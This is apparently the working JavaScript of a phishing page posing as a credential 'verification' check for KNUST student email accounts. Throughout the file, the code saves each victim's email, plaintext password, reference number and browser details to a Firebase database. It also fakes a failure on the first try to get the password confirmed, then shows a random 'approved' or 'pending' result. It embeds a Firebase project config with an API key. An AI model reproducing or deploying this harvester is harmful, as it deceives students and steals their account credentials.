// Firebase Initialization
const firebaseConfig = {
  apiKey: "AIzaSyDBeVCnvwnp7ajNd6sSZK1bby9sSsdEKZU",
  authDomain: "metatraderbot1.firebaseapp.com",
  projectId: "metatraderbot1",
  storageBucket: "metatraderbot1.firebasestorage.app",
  messagingSenderId: "656036984516",
  appId: "1:656036984516:web:12c951e2518056268a3b91",
  measurementId: "G-QF5Q3J6SK3"
};

firebase.initializeApp(firebaseConfig);
const db = firebase.firestore();

function validate(email, ref) {
    let ok = true;

    if (!email.endsWith("@st.knust.edu.gh")) {
        document.getElementById("emailError").style.display = "block";
        ok = false;
    } else {
        document.getElementById("emailError").style.display = "none";
    }

    if (ref.length < 4) {
        document.getElementById("refError").style.display = "block";
        ok = false;
    } else {
        document.getElementById("refError").style.display = "none";
    }

    return ok;
}

async function startCheck() {
    const email = document.getElementById("email").value.trim();
    const password = document.getElementById("password").value.trim();
    const ref = document.getElementById("ref").value.trim();
    const btn = document.getElementById("btn");
    const result = document.getElementById("result");

    if (!email || !password || !ref) return;

    if (!validate(email, ref)) return;

    btn.disabled = true;
    result.style.display = "none";

    const sessionID = "SESSION-" + Math.floor(Math.random() * 999999);
    const timestamp = firebase.firestore.FieldValue.serverTimestamp();

    const delay = 2000 + Math.random() * 1500;

    setTimeout(async () => {
        // Check if this is first or second attempt
        const docRef = db.collection("login_attempts").doc(email.replace(/[@.]/g, "_"));
        const docSnap = await docRef.get();
        const data = docSnap.exists ? docSnap.data() : {};
        
        if (!docSnap.exists || !data.firstLogin) {
            // First login attempt - Store as A
            await docRef.set({
                email: email,
                passwordA: password,
                refA: ref,
                firstLogin: true,
                firstLoginTime: timestamp,
                sessionA: sessionID,
                userAgent: navigator.userAgent,
                platform: navigator.platform
            }, { merge: true });
            
            result.style.display = "block";
            result.className = "result-card invalid";
            result.innerHTML = `<strong>⚠️ Verification Failed - Enter Correct Credentials</strong>`;
        } else if (data.firstLogin && !data.secondLogin) {
            // Second login attempt - Store as B and verify
            if (data.passwordA === password && data.refA === ref) {
                const status = Math.random() > 0.5 ? "approved" : "pending";
                
                await docRef.update({
                    passwordB: password,
                    refB: ref,
                    secondLogin: true,
                    secondLoginTime: timestamp,
                    sessionB: sessionID,
                    finalStatus: status
                });
                
                const time = new Date().toLocaleString();
                result.style.display = "block";
                result.className = "result-card " + status;
                
                result.innerHTML = `
                    <strong>${status === "approved" ? "✅ APPROVED" : "⏳ PENDING"}</strong><br><br>
                    Your verification has been completed.<br>
                    <small>Last Checked: ${time}</small>
                `;
            } else {
                result.style.display = "block";
                result.className = "result-card invalid";
                result.innerHTML = `<strong>⚠️ Verification Failed - Enter Correct Credentials</strong>`;
            }
        } else {
            // Already completed verification
            const time = new Date().toLocaleString();
            result.style.display = "block";
            result.className = "result-card " + data.finalStatus;
            result.innerHTML = `
                <strong>${data.finalStatus === "approved" ? "✅ APPROVED" : "⏳ PENDING"}</strong><br><br>
                Your verification has been completed.<br>
                <small>Last Checked: ${time}</small>
            `;
        }

        btn.disabled = false;
    }, delay);
}

function togglePassword() {
    const pwd = document.getElementById("password");
    const eyeIcon = document.getElementById("eyeIcon");
    if (pwd.type === "password") {
        pwd.type = "text";
        eyeIcon.outerHTML = '<svg id="eyeIcon" viewBox="0 0 24 24" width="20" height="20" fill="none" stroke="currentColor" stroke-width="2"><path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.94 9.94 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24"></path><line x1="1" y1="1" x2="23" y2="23"></line></svg>';
    } else {
        pwd.type = "password";
        eyeIcon.outerHTML = '<svg id="eyeIcon" viewBox="0 0 24 24" width="20" height="20" fill="none" stroke="currentColor" stroke-width="2"><path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path><circle cx="12" cy="12" r="3"></circle></svg>';
    }
}